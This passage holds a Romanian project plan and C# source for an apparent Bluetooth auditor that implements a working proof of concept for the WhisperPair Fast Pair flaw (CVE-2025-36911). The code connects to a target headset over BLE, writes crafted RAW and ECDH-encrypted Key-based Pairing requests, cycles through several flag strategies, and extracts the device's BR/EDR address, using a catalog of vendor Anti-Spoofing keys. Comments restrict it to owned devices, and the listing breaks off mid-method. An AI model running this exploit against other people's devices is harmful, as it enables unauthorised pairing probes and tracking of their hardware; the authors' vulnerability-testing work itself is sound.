- **Corecție crypto (aplicată în 4.2 / 4.3):** conform paperului (§4.3), cheia AES de 128 de biți se derive din **SHA-256 aplicat coordonatei x** a secretului ECDH, nu din hash-ul întregului secret partajat. Qwen a scris generic `sharedSecret`; textul a fost aliniat la paper.
- **Flag adoptat:** `--whisper-poc` (varianta noastră inițială propunea `--fastpair-test`). Modulul rămâne opt-in; `--active-scan` rămâne non-invaziv.
- **Rămâne deschis după răspunsul Qwen:** sursa reproductibilă a cheilor Anti-Spoofing pentru Philips TAT3509; comportamentul WinRT când dispozitivul e deja conectat la PC și interpretarea unui `AccessDenied` la scriere (imun vs. ocupat); validarea layout-ului celor 16 octeți și a nonce-ului contra paperului și a PoC-urilor KU Leuven / `aalex954` / `Bazskillz`; dacă simplul răspuns la scriere e suficient ca dovadă sau e necesar și pasul de passkey/BR-EDR.
- **De verificat pe Windows înainte de cod:** dacă `BluetoothLEAdvertisementWatcher` mai raportează un dispozitiv conectat la PC și dacă `WriteValueAsync` pe `FE2C1234` e permis fără bonding. Aceste observații se adaugă în OUTPUT, nu în plan.

## 5. Implementare PoC WhisperPair (RAW Key-based Pairing)

> **Stare:** cod scris pe `cod_test`, **nu** încă rulat pe Windows. OUTPUT-ul real se adaugă în `flux.md` doar după ce utilizatorul trimite rularea. Logica de builder/parser a fost verificată separat printr-un mirror Python (13 verificări OK), dar compilarea C# și testul pe hardware rămân pe Windows (`dotnet` nu există în mediul Linux de lucru).

### 5.1 Decizie față de planul §4

Cheia Anti-Spoofing rămâne blocaj pentru varianta criptată din paper. PoC-urile publice (`Bazskillz/WhisperPair-PoC`, `aalex954/whisperpair-poc-tool`) arată însă că multe dispozitive vulnerabile acceptă cereri **RAW**, fără cheie publică și fără ECDH. Am implementat întâi această cale:

- cerere de 16 octeți: `[0x00][flags][adresa Provider x6][salt x8]`;
- flags: `0x11` (RAW), `0x0A` (retroactiv), `0x10` (răspuns extins);
- răspunsul poate veni în clar, criptat cu `salt||0000000000000000`, sau cu adresa BR/EDR în alt offset.

Varianta cu ECDH + Anti-Spoofing rămâne documentată în §4 și **nu** e implementată.

### 5.2 Fișiere noi / modificate

| Fișier | Rol |
|---|---|
| `ActiveDetection/FastPairCrypto.cs` | `DeriveSessionKeyFromX` (SHA-256 pe coordonata x, 16 octeți), `EncryptBlock` / `DecryptBlock` AES-128-ECB |
| `ActiveDetection/KeyBasedPairingProber.cs` | conectare GATT retry, abonare la notificări `0xFE2C1234`, 4 strategii RAW, parsare răspuns, `WhisperPairResult` |
| `ActiveDetection/WhisperPairSelfTest.cs` | teste deterministe fără hardware (layout cerere, parse răspuns, vector NIST AES) |
| `Models/ScanOptions.cs` | flag `--whisper-poc[=< MAC >]` și `--whisper-selftest` |
| `Models/BluetoothDeviceRecord.cs` | flag nou `WhisperPairActiveConfirmed` |
| `Analysis/ReconEngine.cs` | confirmarea activă devine semnal și ridică `WHISPERPAIR-GFPS` la `Probabil` |
| `Program.cs` | blocul 5: rulează PoC-ul doar cu țintă explicită, salvează istoricul și rerulează triajul |

Nu se face: pairing BR/EDR, scriere Account Key, sunet/"ring", întreruperea conexiunii curente. Modul e **opt-in** și necesită filtru MAC.

"\alpha01\ActiveDetection\FastPairCrypto.cs"
```csharp
using System;
using System.Security.Cryptography;

namespace BluetoothAuditor;

/// <summary>
/// Helperi cripto folosiți de PoC-ul WhisperPair.
///
/// Implementare deliberat limitată: conține doar derivarea cheii de sesiune și
/// AES-128-ECB pe un singur bloc. Generarea perechii ECDH și obținerea cheii
/// publice Anti-Spoofing rămân în plan (vezi flux.md §4), deoarece strategiile
/// RAW testate aici nu folosesc cheia publică.
/// </summary>
public static class FastPairCrypto
{
    /// <summary>
    /// Conform specificației Fast Pair: cheia AES de 128 de biți este
    /// SHA-256(coordonata x a secretului ECDH), trunchiat la 16 octeți.
    /// </summary>
    public static byte[] DeriveSessionKeyFromX(byte[] xCoordinate)
    {
        ArgumentNullException.ThrowIfNull(xCoordinate);

        byte[] hash = SHA256.HashData(xCoordinate);
        byte[] key = new byte[16];
        Array.Copy(hash, key, 16);
        return key;
    }

    /// <summary>AES-128-ECB, exact un bloc de 16 octeți, fără padding.</summary>
    public static byte[] EncryptBlock(byte[] key, byte[] block)
    {
        ValidateBlock(key, block);
        using Aes aes = Aes.Create();
        aes.Mode = CipherMode.ECB;
        aes.Padding = PaddingMode.None;
        aes.Key = key;
        return aes.EncryptEcb(block, PaddingMode.None);
    }

    /// <summary>AES-128-ECB, exact un bloc de 16 octeți, fără padding.</summary>
    public static byte[] DecryptBlock(byte[] key, byte[] block)
    {
        ValidateBlock(key, block);
        using Aes aes = Aes.Create();
        aes.Mode = CipherMode.ECB;
        aes.Padding = PaddingMode.None;
        aes.Key = key;
        return aes.DecryptEcb(block, PaddingMode.None);
    }

    private static void ValidateBlock(byte[] key, byte[] block)
    {
        ArgumentNullException.ThrowIfNull(key);
        ArgumentNullException.ThrowIfNull(block);
        if (key.Length != 16)
            throw new ArgumentException("Cheia AES trebuie să aibă exact 16 octeți.", nameof(key));
        if (block.Length != 16)
            throw new ArgumentException("Blocul AES trebuie să aibă exact 16 octeți.", nameof(block));
    }
}
```

"\alpha01\ActiveDetection\FastPairEncryptedPairing.cs"
```csharp
using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Text.Json;

namespace BluetoothAuditor;

/// <summary>
/// Implementarea completă a cererii Fast Pair Key-based Pairing, portată din
/// toolkit-ul oficial KU Leuven-COSIC (<c>toolkit-server/src/protocol.ts</c>).
///
/// Spre deosebire de PoC-ul RAW din <see cref="KeyBasedPairingProber"/>, aici se
/// generează o pereche ECDH P-256 efemeră, se derivează cheia de sesiune cu
/// cheia publică Anti-Spoofing a providerului și se criptează cererea cu
/// AES-128-ECB. Exact aici era blocajul testelor pe Philips TAT3509: dispozitivul
/// decompose corect cererile plaintext și le ignoră, conform specificației.
///
/// Cod demonstrativ, rulat doar pe dispozitive propriare / autorizate.
/// Nu scrie Account Key, nu face pairing BR/EDR și nu întrerupe conexiuni.
/// </summary>
public static class FastPairEncryptedPairing
{
    /// <summary>[0x00][0x00][adresă BLE x6][nonce x8] = 16 octeți.</summary>
    public const int RequestLength = 16;

    /// <summary>Punct P-256 necomprimat fără prefixul 0x04: X(32) || Y(32).</summary>
    public const int PublicKeyLength = 64;

    /// <summary>Cererea criptată urmată de cheia publică efemeră: 16 + 64.</summary>
    public const int PayloadLength = RequestLength + PublicKeyLength;

    public sealed record EphemeralKey(byte[] Private, byte[] Public);

    public sealed record EncryptedRequest(byte[] Payload, byte[] SessionKey, byte[] Nonce);

    /// <summary>Generează o pereche ECDH P-256 efemeră, exact ca <c>createECDH("prime256v1")</c>.</summary>
    public static EphemeralKey GenerateEphemeralKeyPair()
    {
        using ECDiffieHellman ecdh = ECDiffieHellman.Create(ECCurve.NamedCurves.nistP256);
        ECParameters p = ecdh.ExportParameters(includePrivateParameters: true);
        return new EphemeralKey(p.D!, Concat(p.Q.X!, p.Q.Y!));
    }

    /// <summary>
    /// Construiește o pereche deterministă din vectori de test (cheie privată +
    /// coordonatele cheii publice), fără a folosi generatorul de chei al sistemului.
    /// </summary>
    public static EphemeralKey CreateEphemeralKeyPair(byte[] privateKey, byte[] publicKey)
    {
        if (privateKey.Length != 32)
            throw new ArgumentException("Cheia privată P-256 trebuie să aibă 32 de octeți.", nameof(privateKey));
        if (publicKey.Length != PublicKeyLength)
            throw new ArgumentException($"Cheia publică trebuie să aibă {PublicKeyLength} de octeți.", nameof(publicKey));

        (byte[] x, byte[] y) = Split(publicKey);
        var privateParameters = new ECParameters
        {
            Curve = ECCurve.NamedCurves.nistP256,
            D = privateKey,
            Q = new ECPoint { X = x, Y = y }
        };

        using ECDiffieHellman ecdh = ECDiffieHellman.Create();
        ecdh.ImportParameters(privateParameters);
        ECParameters exported = ecdh.ExportParameters(includePrivateParameters: true);
        return new EphemeralKey(exported.D!, Concat(exported.Q.X!, exported.Q.Y!));
    }

    /// <summary>
    /// Derivează cheia AES-128 conform specificației Fast Pair:
    /// primele 16 octeți din SHA-256(coordonata x a secretului ECDH).
    /// </summary>
    public static byte[] DeriveSessionKey(EphemeralKey ephemeral, byte[] providerPublicKey)
    {
        if (providerPublicKey.Length != PublicKeyLength)
            throw new ArgumentException($"Cheia publică Anti-Spoofing trebuie să aibă {PublicKeyLength} de octeți.",
                nameof(providerPublicKey));

        (byte[] px, byte[] py) = Split(providerPublicKey);
        (byte[] ex, byte[] ey) = Split(ephemeral.Public);
        using ECDiffieHellman seeker = ECDiffieHellman.Create();
        seeker.ImportParameters(new ECParameters
        {
            Curve = ECCurve.NamedCurves.nistP256,
            D = ephemeral.Private,
            Q = new ECPoint { X = ex, Y = ey }
        });

        using ECDiffieHellman provider = ECDiffieHellman.Create();
        provider.ImportParameters(new ECParameters
        {
            Curve = ECCurve.NamedCurves.nistP256,
            Q = new ECPoint { X = px, Y = py }
        });

        byte[] xCoordinate = seeker.DeriveRawSecretAgreement(provider.PublicKey);
        return FastPairCrypto.DeriveSessionKeyFromX(xCoordinate);
    }

    /// <summary>
    /// Construiește payload-ul de 80 de octeți scris în FE2C1234:
    /// AES-128-ECB([00][00][adresă][nonce]) || cheie publică efemeră (fără 0x04).
    /// </summary>
    public static EncryptedRequest BuildRequest(
        string providerMac,
        byte[] providerPublicKey,
        EphemeralKey? ephemeral = null,
        byte[]? nonce = null)
    {
        ephemeral ??= GenerateEphemeralKeyPair();
        nonce ??= RandomNumberGenerator.GetBytes(8);
        if (nonce.Length != 8)
            throw new ArgumentException("Nonce-ul Fast Pair are exact 8 octeți.", nameof(nonce));

        byte[] key = DeriveSessionKey(ephemeral, providerPublicKey);

        byte[] raw = new byte[RequestLength];
        raw[0] = 0x00; // KEY_BASED_PAIRING_REQUEST
        raw[1] = 0x00; // flags: initiate bonding, fără "retroactive"
        Array.Copy(ParseMac(providerMac), 0, raw, 2, 6);
        Array.Copy(nonce, 0, raw, 8, 8);

        byte[] ciphertext = FastPairCrypto.EncryptBlock(key, raw);
        byte[] payload = new byte[PayloadLength];
        Array.Copy(ciphertext, 0, payload, 0, RequestLength);
        Array.Copy(ephemeral.Public, 0, payload, RequestLength, PublicKeyLength);

        return new EncryptedRequest(payload, key, nonce);
    }

    /// <summary>
    /// Decriptează răspunsul providerului ([0x01][BR/EDR addr x6][zero x9])
    /// cu cheia de sesiune derivată mai devreme.
    /// </summary>
    public static string? DecryptResponse(byte[] sessionKey, byte[] notification)
    {
        if (sessionKey.Length != 16 || notification.Length != RequestLength)
            return null;

        byte[] plain = FastPairCrypto.DecryptBlock(sessionKey, notification);
        if (plain[0] != 0x01)
            return null;

        return FormatMac(plain, 1);
    }

    private static (byte[] X, byte[] Y) Split(byte[] uncompressed)
    {
        byte[] x = new byte[32];
        byte[] y = new byte[32];
        Array.Copy(uncompressed, 0, x, 0, 32);
        Array.Copy(uncompressed, 32, y, 0, 32);
        return (x, y);
    }

    private static byte[] Concat(byte[] x, byte[] y)
    {
        byte[] result = new byte[64];
        Array.Copy(x, 0, result, 0, 32);
        Array.Copy(y, 0, result, 32, 32);
        return result;
    }

    private static byte[] ParseMac(string mac)
    {
        string hex = new string(mac.Where(Uri.IsHexDigit).ToArray()).ToUpperInvariant();
        if (hex.Length != 12)
            throw new ArgumentException($"Adresa MAC trebuie să aibă 12 cifre hex: '{mac}'.", nameof(mac));
        return Convert.FromHexString(hex);
    }

    private static string FormatMac(byte[] data, int offset)
    {
        return string.Join(":", data.Skip(offset).Take(6)
            .Select(b => b.ToString("X2", CultureInfo.InvariantCulture)));
    }
}

/// <summary>
/// Catalogul celor 25 de modele cu chei publice Anti-Spoofing, extras din
/// cache-ul oficial <c>toolkit-server/device-info.json</c> al harness-ului
/// KU Leuven. Este necesar pentru că cererea criptată nu poate fi construită
/// fără cheia publică a providerului pentru acel Model ID.
/// </summary>
public static class FastPairCatalog
{
    public sealed record Model(int ModelId, string Name, string Vendor, string PublicKeyHex);

    public static IReadOnlyList<Model> Load(string path)
    {
        using JsonDocument doc = JsonDocument.Parse(File.ReadAllText(path));
        var models = new List<Model>();
        foreach (JsonElement item in doc.RootElement.GetProperty("models").EnumerateArray())
        {
            models.Add(new Model(
                item.GetProperty("modelId").GetInt32(),
                item.GetProperty("name").GetString() ?? string.Empty,
                item.GetProperty("vendor").GetString() ?? string.Empty,
                item.GetProperty("publicKey").GetString() ?? string.Empty));
        }
        return models;
    }

    public static Model? Find(IReadOnlyList<Model> catalog, int modelId) =>
        catalog.FirstOrDefault(m => m.ModelId == modelId);
}
```

"\alpha01\ActiveDetection\KeyBasedPairingProber.cs"
```csharp
using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices.WindowsRuntime;
using System.Security.Cryptography;
using System.Threading;
using System.Threading.Tasks;
using Windows.Devices.Bluetooth;
using Windows.Devices.Bluetooth.GenericAttributeProfile;

namespace BluetoothAuditor;

/// <summary>
/// Strategii de cerere Key-based Pairing (0xFE2C1234) testate de PoC-urile publice.
/// Varianta RAW nu conține cheia publică Anti-Spoofing, deci nu depinde de
/// baza de date Google (blocajul din planul inițial).
/// </summary>
public enum WhisperPairStrategy
{
    RawKbp,              // 0x00 0x11 | adresă | salt(8) - cea mai comună implementare vulnerabilă
    RawWithSeeker,       // 0x00 0x11 | adresă | adresă seeker(6) | salt(2)
    Retroactive,         // 0x00 0x0A | adresă | seeker(6) | salt(2)
    Extended,            // 0x00 0x10 | adresă | salt(8) - răspuns extins
    NoFlags,             // 0x00 0x00 | adresă | salt(8) - fără niciun flag
    InitiateBondingOnly, // 0x00 0x01 | adresă | salt(8) - doar bitul 0 (initiate bonding)
    EncryptedSpec        // protocol oficial: ECDH P-256 + AES-128-ECB cu cheia Anti-Spoofing
}

public sealed class WhisperPairResult
{
    public string TargetMac { get; set; } = string.Empty;
    public bool Connected { get; set; }
    public bool ServiceFound { get; set; }
    public bool WriteAccepted { get; set; }
    public bool ProviderReplied { get; set; }
    public bool IsVulnerable => ProviderReplied;
    public string? BrEdrAddressObserved { get; set; }
    public string? StrategyUsed { get; set; }
    public List<string> Notifications { get; } = new();
    public List<string> Attempts { get; } = new();
    public string Evidence { get; set; } = string.Empty;
}

/// <summary>
/// PoC **non-invaziv** pentru CVE-2025-36911: scrie o cerere Key-based Pairing
/// și așteaptă notificarea de răspuns. Nu face pairing BR/EDR, nu scrie Account
/// Key, nu declanșează sunet și nu întrerupe conexiunea curentă a utilizatorului.
///
/// Utilizare autorizată, doar pe dispozitive proprii.
/// </summary>
public static class KeyBasedPairingProber
{
    private const string FastPairServiceMarker = "fe2c";
    private const string KeyBasedPairingUuid = "fe2c1234";

    /// <summary>
    /// Construiește cererea de 16 octeți și secretul folosit la decriptarea
    /// răspunsului (salt-ul completat cu zerouri, conform PoC-urilor publice).
    /// </summary>
    public static (byte[] Request, byte[] SharedSecret) BuildRequest(
        WhisperPairStrategy strategy,
        string targetMac,
        string? seekerMac = null)
    {
        if (strategy == WhisperPairStrategy.EncryptedSpec)
        {
            throw new ArgumentException(
                "Strategia EncryptedSpec necesită cheia publică Anti-Spoofing; " +
                "folosește FastPairEncryptedPairing.BuildRequest.", nameof(strategy));
        }

        byte[] target = ParseMac(targetMac);

        byte flags = strategy switch
        {
            WhisperPairStrategy.RawKbp or WhisperPairStrategy.RawWithSeeker => 0x11,
            WhisperPairStrategy.Retroactive => 0x0A,
            WhisperPairStrategy.Extended => 0x10,
            WhisperPairStrategy.NoFlags => 0x00,
            WhisperPairStrategy.InitiateBondingOnly => 0x01,
            _ => throw new ArgumentOutOfRangeException(nameof(strategy))
        };

        byte[] request = new byte[16];
        request[0] = 0x00; // KEY_BASED_PAIRING_REQUEST
        request[1] = flags;
        Array.Copy(target, 0, request, 2, 6);

        if (strategy == WhisperPairStrategy.RawWithSeeker || strategy == WhisperPairStrategy.Retroactive)
        {
            byte[] seeker = string.IsNullOrWhiteSpace(seekerMac)
                ? new byte[6]
                : ParseMac(seekerMac);
            Array.Copy(seeker, 0, request, 8, 6);
            byte[] salt2 = RandomNumberGenerator.GetBytes(2);
            Array.Copy(salt2, 0, request, 14, 2);
            return (request, RandomNumberGenerator.GetBytes(16));
        }

        byte[] salt8 = RandomNumberGenerator.GetBytes(8);
        Array.Copy(salt8, 0, request, 8, 8);
        byte[] sharedSecret = new byte[16];
        Array.Copy(salt8, 0, sharedSecret, 0, 8);
        return (request, sharedSecret);
    }

    /// <summary>
    /// Extrage adresa BR/EDR din notificare: răspuns standard, răspuns extins,
    /// variantă criptată cu secretulPartajat sau pattern valid de MAC.
    /// </summary>
    public static string? ParseProviderAddress(byte[] data, byte[]? sharedSecret = null)
    {
        if (data == null || data.Length < 7)
            return null;

        if (data[0] == 0x01)
        {
            string? addr = FormatMac(data, 1);
            if (IsPlausibleMac(addr)) return addr;
        }

        if (data[0] == 0x02 && data.Length >= 9 && data[2] >= 1)
        {
            string? addr = FormatMac(data, 3);
            if (IsPlausibleMac(addr)) return addr;
        }

        if (sharedSecret != null && sharedSecret.Length == 16 && data.Length == 16)
        {
            try
            {
                byte[] plain = FastPairCrypto.DecryptBlock(sharedSecret, data);
                if (plain[0] == 0x01)
                {
                    string? addr = FormatMac(plain, 1);
                    if (IsPlausibleMac(addr)) return addr;
                }
            }
            catch (CryptographicException)
            {
                // Răspunsul nu e criptat cu acest secret; se continuă cu scanarea.
            }
        }

        for (int offset = 0; offset <= data.Length - 6; offset++)
        {
            string? addr = FormatMac(data, offset);
            if (IsPlausibleMac(addr)) return addr;
        }

        return null;
    }

    /// <summary>
    /// Rulează scenariul pe o țintă explicită. Nu verifică pairing mode-ul:
    /// exact asta este obiectul testului (CVE-2025-36911).
    /// </summary>
    public static async Task<WhisperPairResult> ExecuteAsync(
        BluetoothDeviceRecord record,
        int timeoutSeconds = 15,
        int maxRetries = 3,
        int responseTimeoutSeconds = 12,
        byte[]? providerPublicKey = null,
        int? modelId = null,
        bool encryptedOnly = false,
        CancellationToken ct = default)
    {
        var result = new WhisperPairResult { TargetMac = record.MacAddress };

        if (!ulong.TryParse(record.MacAddress, NumberStyles.HexNumber,
                CultureInfo.InvariantCulture, out ulong btAddress))
        {
            result.Evidence = "MAC invalid în înregistrare.";
            return result;
        }

        BluetoothAddressType addressType =
            string.Equals(record.Advertisement?.AddressKind, "Public", StringComparison.OrdinalIgnoreCase)
                ? BluetoothAddressType.Public
                : BluetoothAddressType.Random;

        Console.WriteLine($"  -> [WHISPER-POC] Conectare BLE la {record.MacAddress} ({addressType})...");

        BluetoothLEDevice? device = null;
        for (int attempt = 1; attempt <= maxRetries; attempt++)
        {
            ct.ThrowIfCancellationRequested();
            try
            {
                var connectTask = BluetoothLEDevice.FromBluetoothAddressAsync(btAddress, addressType).AsTask();
                var timeoutTask = Task.Delay(TimeSpan.FromSeconds(timeoutSeconds), ct);
                var finished = await Task.WhenAny(connectTask, timeoutTask);

                if (finished == timeoutTask)
                {
                    result.Attempts.Add($"conectare {attempt}/{maxRetries}: timeout {timeoutSeconds}s");
                    continue;
                }

                device = await connectTask;
                if (device != null)
                {
                    result.Connected = true;
                    result.Attempts.Add($"conectare {attempt}/{maxRetries}: OK");
                    break;
                }
            }
            catch (Exception ex)
            {
                result.Attempts.Add($"conectare {attempt}/{maxRetries}: {ex.Message}");
            }

            if (attempt < maxRetries)
                await Task.Delay(2000, ct);
        }

        if (device == null)
        {
            result.Evidence = "Conectarea GATT a eșuat; nu s-a putut testa Key-based Pairing.";
            foreach (string attempt in result.Attempts)
                Console.WriteLine($"  -> [WHISPER-POC] {attempt}");
            return result;
        }

        using (device)
        {
            GattDeviceServicesResult? services = null;
            for (int attempt = 1; attempt <= maxRetries; attempt++)
            {
                try
                {
                    services = await device.GetGattServicesAsync(BluetoothCacheMode.Uncached);
                    if (services.Status == GattCommunicationStatus.Success)
                        break;
                    result.Attempts.Add($"enumerare {attempt}/{maxRetries}: {services.Status}");
                }
                catch (Exception ex)
                {
                    result.Attempts.Add($"enumerare {attempt}/{maxRetries}: {ex.Message}");
                }
                if (attempt < maxRetries)
                    await Task.Delay(1500, ct);
            }

            if (services == null || services.Status != GattCommunicationStatus.Success)
            {
                result.Evidence = "Enumerarea serviciilor GATT a eșuat.";
                return result;
            }

            using var fastPairService = services.Services.FirstOrDefault(s =>
                s.Uuid.ToString().Contains(FastPairServiceMarker, StringComparison.OrdinalIgnoreCase));

            if (fastPairService == null)
            {
                result.Evidence = "Serviciul 0xFE2C nu e expus prin GATT; ținta nu e testabilă prin această metodă.";
                return result;
            }
            result.ServiceFound = true;

            var charsResult = await fastPairService.GetCharacteristicsAsync(BluetoothCacheMode.Uncached);
            if (charsResult.Status != GattCommunicationStatus.Success)
            {
                result.Evidence = $"Enumerarea caracteristicilor 0xFE2C a eșuat: {charsResult.Status}";
                return result;
            }

            Console.WriteLine("  -> [WHISPER-POC] Caracteristici 0xFE2C (diagnostic):");
            foreach (var ch in charsResult.Characteristics)
                Console.WriteLine($"     {ch.Uuid} | {ch.CharacteristicProperties}");

            // Rezolvă cheia publică Anti-Spoofing pentru protocolul criptat:
            // fie primită explicit, fie din catalogul celor 25 de modele, pe baza
            // Model ID-ului citit din caracteristica FE2C1233.
            if (providerPublicKey == null)
            {
                // Prioritate: Model ID setat manual (--model-id), exact ca pasul
                // „Set Model ID” din UI-ul harness-ului. Căștile deja împerecheate
                // nu mai difuzează Model ID-ul de 3 octeți, iar FE2C1233 returnează
                // 0 octeți prin WinRT, deci citirea automată nu e folosibilă.
                if (modelId == null)
                {
                    modelId = await TryReadModelIdAsync(charsResult);
                }
                else
                {
                    Console.WriteLine($"  -> [WHISPER-POC] Model ID setat manual: 0x{modelId.Value:X6} ({modelId.Value}).");
                }

                if (modelId is int id)
                {
                    var model = FastPairCatalog.Find(LoadCatalog(), id);
                    if (model != null)
                    {
                        providerPublicKey = Convert.FromHexString(model.PublicKeyHex);
                        Console.WriteLine($"  -> [WHISPER-POC] Model ID 0x{id:X6} ({model.Name}, {model.Vendor}): cheie Anti-Spoofing găsită.");
                    }
                    else
                    {
                        Console.WriteLine($"  -> [WHISPER-POC] Model ID 0x{id:X6} nu e în catalog; rămâne doar modul RAW.");
                    }
                }
                else
                {
                    Console.WriteLine("  -> [WHISPER-POC] Model ID indisponibil; rămâne doar modul RAW.");
                }
            }

            var characteristic = charsResult.Characteristics.FirstOrDefault(c =>
                c.Uuid.ToString().Contains(KeyBasedPairingUuid, StringComparison.OrdinalIgnoreCase)) ??
                charsResult.Characteristics.FirstOrDefault(c =>
                    c.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Write) ||
                    c.CharacteristicProperties.HasFlag(GattCharacteristicProperties.WriteWithoutResponse));

            if (characteristic == null)
            {
                result.Evidence = "Caracteristica Key-based Pairing (0xFE2C1234) nu e prezentă.";
                return result;
            }

            bool canWrite =
                characteristic.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Write) ||
                characteristic.CharacteristicProperties.HasFlag(GattCharacteristicProperties.WriteWithoutResponse);

            if (!canWrite)
            {
                result.Evidence = $"Caracteristica {characteristic.Uuid} nu permite scriere " +
                                  $"({characteristic.CharacteristicProperties}).";
                return result;
            }

            // Abonează TOATE caracteristicile cu Notify/Indicate din 0xFE2C.
            // Răspunsul KBP ar trebui să vină pe 0xFE2C1234, dar diagnosticăm și
            // cazul în care firmware-ul trimite pe altă caracteristică.
            var notifyCharacteristics = charsResult.Characteristics.Where(c =>
                c.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Notify) ||
                c.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Indicate)).ToList();

            if (notifyCharacteristics.Count == 0)
            {
                result.Evidence = "Nicio caracteristică 0xFE2C nu suportă Notify/Indicate.";
                return result;
            }

            TaskCompletionSource<byte[]> pending =
                new(TaskCreationOptions.RunContinuationsAsynchronously);

            void OnValueChanged(GattCharacteristic sender, GattValueChangedEventArgs args)
            {
                try
                {
                    byte[] payload = args.CharacteristicValue.ToArray();
                    string hex = Convert.ToHexString(payload);
                    result.Notifications.Add($"{sender.Uuid}:{hex}");
                    Console.WriteLine($"  -> [WHISPER-POC] Notificare pe {sender.Uuid} ({payload.Length} octeți): {hex}");
                    pending.TrySetResult(payload);
                }
                catch (Exception ex)
                {
                    pending.TrySetException(ex);
                }
            }

            var subscribed = new List<GattCharacteristic>();
            try
            {
                foreach (var ch in notifyCharacteristics)
                {
                    var mode = ch.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Notify)
                        ? GattClientCharacteristicConfigurationDescriptorValue.Notify
                        : GattClientCharacteristicConfigurationDescriptorValue.Indicate;

                    var cccd = await ch.WriteClientCharacteristicConfigurationDescriptorAsync(mode);
                    Console.WriteLine($"  -> [WHISPER-POC] CCCD {ch.Uuid} -> {mode}: {cccd}");

                    if (cccd == GattCommunicationStatus.Success)
                    {
                        ch.ValueChanged += OnValueChanged;
                        subscribed.Add(ch);
                    }
                }

                if (subscribed.Count == 0)
                {
                    result.Evidence = "Activarea Notify/Indicate a eșuat pe toate caracteristicile 0xFE2C.";
                    return result;
                }

                var strategies = new List<WhisperPairStrategy>();
                // Cererea conformă specificației are prioritate: dacă dispozitivul o
                // acceptă, nu mai pierdem timp cu variantele RAW, care oricum sunt ignorate
                // de un provider care validează criptarea.
                if (providerPublicKey != null)
                    strategies.Add(WhisperPairStrategy.EncryptedSpec);

                if (!encryptedOnly || providerPublicKey == null)
                {
                    strategies.AddRange(new[]
                    {
                        WhisperPairStrategy.RawKbp,
                        WhisperPairStrategy.Retroactive,
                        WhisperPairStrategy.Extended,
                        WhisperPairStrategy.NoFlags,
                        WhisperPairStrategy.InitiateBondingOnly,
                        WhisperPairStrategy.RawWithSeeker
                    });
                }

                foreach (var strategy in strategies)
                {
                    ct.ThrowIfCancellationRequested();
                    pending = new TaskCompletionSource<byte[]>(TaskCreationOptions.RunContinuationsAsynchronously);

                    byte[] request;
                    byte[] sharedSecret;
                    if (strategy == WhisperPairStrategy.EncryptedSpec)
                    {
                        var encrypted = FastPairEncryptedPairing.BuildRequest(
                            record.MacAddress, providerPublicKey!);
                        request = encrypted.Payload;
                        sharedSecret = encrypted.SessionKey;
                    }
                    else
                    {
                        (request, sharedSecret) = BuildRequest(strategy, record.MacAddress);
                    }
                    string hexRequest = Convert.ToHexString(request);
                    Console.WriteLine($"  -> [WHISPER-POC] {strategy}: scriere {hexRequest}");

                    GattCommunicationStatus writeStatus;
                    try
                    {
                        writeStatus = await characteristic.WriteValueAsync(
                            request.AsBuffer(), GattWriteOption.WriteWithResponse);

                        if (writeStatus != GattCommunicationStatus.Success)
                        {
                            result.Attempts.Add($"{strategy}: WithResponse refuzat ({writeStatus}); încerc WriteWithoutResponse");
                            writeStatus = await characteristic.WriteValueAsync(
                                request.AsBuffer(), GattWriteOption.WriteWithoutResponse);
                        }
                    }
                    catch (Exception ex)
                    {
                        string detail = string.IsNullOrWhiteSpace(ex.Message)
                            ? ex.GetType().Name
                            : $"{ex.GetType().Name}: {ex.Message}";
                        result.Attempts.Add($"{strategy}: excepție la scriere: {detail}");
                        continue;
                    }

                    if (writeStatus != GattCommunicationStatus.Success)
                    {
                        result.Attempts.Add($"{strategy}: scriere refuzată ({writeStatus})");
                        continue;
                    }

                    result.WriteAccepted = true;
                    result.Attempts.Add($"{strategy}: scriere acceptată");

                    // Harness-ul oficial lasă întregul atac să ruleze 25 s
                    // (toolkit-server/src/index.ts). Pentru cererea conformă
                    // specificației folosim aceeași fereastră; variantele RAW au
                    // arătat deja că nu primesc răspuns, deci așteptăm mai puțin.
                    int waitSeconds = strategy == WhisperPairStrategy.EncryptedSpec
                        ? Math.Max(responseTimeoutSeconds, 25)
                        : responseTimeoutSeconds;

                    var responseTask = await Task.WhenAny(
                        pending.Task,
                        Task.Delay(TimeSpan.FromSeconds(waitSeconds), ct));

                    if (responseTask != pending.Task)
                    {
                        result.Attempts.Add($"{strategy}: fără răspuns în {waitSeconds}s");
                        continue;
                    }

                    byte[] response = await pending.Task;
                    result.ProviderReplied = true;
                    result.StrategyUsed = strategy.ToString();
                    result.BrEdrAddressObserved = ParseProviderAddress(response, sharedSecret);
                    result.Evidence = string.IsNullOrEmpty(result.BrEdrAddressObserved)
                        ? $"Providerul a răspuns la {strategy}, dar adresa BR/EDR nu a putut fi extrasă."
                        : $"Providerul a răspuns la {strategy}; adresă BR/EDR: {result.BrEdrAddressObserved}.";
                    Console.WriteLine($"  -> [!] {result.Evidence}");
                    break;
                }

                if (!result.ProviderReplied)
                {
                    result.Evidence = result.WriteAccepted
                        ? "Scrierea a fost acceptată, dar Providerul nu a răspuns; nu declarăm vulnerabilitate."
                        : "Nicio strategie nu a fost acceptată la scriere; ținta pare să enforce-uiască regula.";
                }
            }
            finally
            {
                foreach (var ch in subscribed)
                    ch.ValueChanged -= OnValueChanged;
            }
        }

        foreach (string attempt in result.Attempts)
            Console.WriteLine($"  -> [WHISPER-POC] {attempt}");

        return result;
    }

    private static IReadOnlyList<FastPairCatalog.Model> LoadCatalog()
    {
        string path = Path.Combine(AppContext.BaseDirectory, "fastpair_models.json");
        return File.Exists(path) ? FastPairCatalog.Load(path) : Array.Empty<FastPairCatalog.Model>();
    }

    /// <summary>
    /// Citește Model ID-ul Fast Pair din caracteristica FE2C1233 și îl
    /// interpretează în ambele ordini de octeți, alegând varianta din catalog.
    /// </summary>
    private static async Task<int?> TryReadModelIdAsync(GattCharacteristicsResult charsResult)
    {
        var modelChar = charsResult.Characteristics.FirstOrDefault(c =>
            c.Uuid.ToString().Contains("fe2c1233", StringComparison.OrdinalIgnoreCase));
        if (modelChar == null)
        {
